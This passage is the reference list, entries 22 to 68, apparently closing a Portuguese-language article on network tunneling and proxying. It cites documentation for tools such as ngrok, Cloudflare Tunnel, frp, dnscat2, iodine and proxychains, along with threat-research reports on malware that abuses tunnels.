- [22] [manual do PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [opções de linha de comando do PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [comando netsh interface portproxy da Microsoft](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README do SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [documentação do Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [regras de proxificação do Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [manual do OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README do YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README do iodine](https://code.kryo.se/iodine/README.html)
- [32] [README do dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README do dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README do proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Nomes de domínio — implementação e especificação](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README do ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [CLI do agente ngrok](https://ngrok.com/docs/agent/cli)
- [40] [interface de inspeção web do ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [hosts virtuais do ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [configuração v2 do agente ngrok](https://ngrok.com/docs/agent/config/v2)
- [43] [visão geral do Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Parâmetros de origem do Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Configuração do Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Arquivo de configuração do Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Parâmetros de execução do Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Conceitos do frp](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Gateway de túnel SSH do frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Documentação de rede do QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README do wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Repositório do código-fonte do NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: uma tailnet com CDN na frente a partir de um BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Comandos da CLI do Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer e tunelamento](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - Backdoor ClingSTUN para Linux abusa da infraestrutura pública de STUN](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Utilitários de travessia de sessão para NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Requisitos comportamentais de NAT para UDP unicast](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [README do Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - O malware Kothamine usa o tailcat do Tailscale para escapar à detecção de rede](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [README do Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Configuração do Yggdrasil: conexão com pares](https://yggdrasil-network.github.io/configuration.html)
- [66] [FAQ do Yggdrasil: anonimato e peering](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: backdoor MythicRatatoskr com suporte ao Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - Nem Tudo que Reluz é Ouro](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
